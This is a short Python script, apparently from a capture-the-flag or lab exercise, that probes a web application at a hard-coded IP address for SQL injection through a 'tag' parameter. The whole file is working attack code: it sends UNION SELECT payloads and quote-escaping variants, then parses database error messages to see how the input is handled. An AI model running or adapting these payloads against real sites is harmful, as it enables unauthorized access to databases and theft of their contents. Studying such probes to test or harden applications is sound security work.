# -*- coding: utf-8 -*-
"""Diagnose how single quotes inside the tag payload are handled."""
import re, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def show(tag):
    r = S.get(BASE + "/", params={"tag": tag}, timeout=25)
    b = r.text
    if "Fatal error" in b:
        m = re.search(r"General error: (.*?) in /app", b, re.S)
        msg = " ".join(m.group(1).split()) if m else " ".join(b.split())[:200]
        print("%-50r ERR  %s" % (tag, msg[:160]))
        return
    n = len(re.findall(r'<a href="/\?p=', b))
    print("%-50r OK   len=%d posts=%d" % (tag, len(b), n))


tests = [
    "'MK'",
    "and 1=2 union select 1,'MK',3,4,5,6-- -",
    "and 1=2 union select 1,char(77)||char(75),3,4,5,6-- -",
    "and 1=2 union select 1,0x4D4B,3,4,5,6-- -",
    "and 1=2 union select 1,77,3,4,5,6-- -",
    "A'B",
    "A''B",
    "A'||'B",
    "and 1=2 union select 'A',2,3,4,5,6-- -",
    "and 1=2 union select 1,'A',3,4,5,6-- -",
    "and 1=2 union select 1,2,'A',4,5,6-- -",
]
for t in tests:
    show(t)
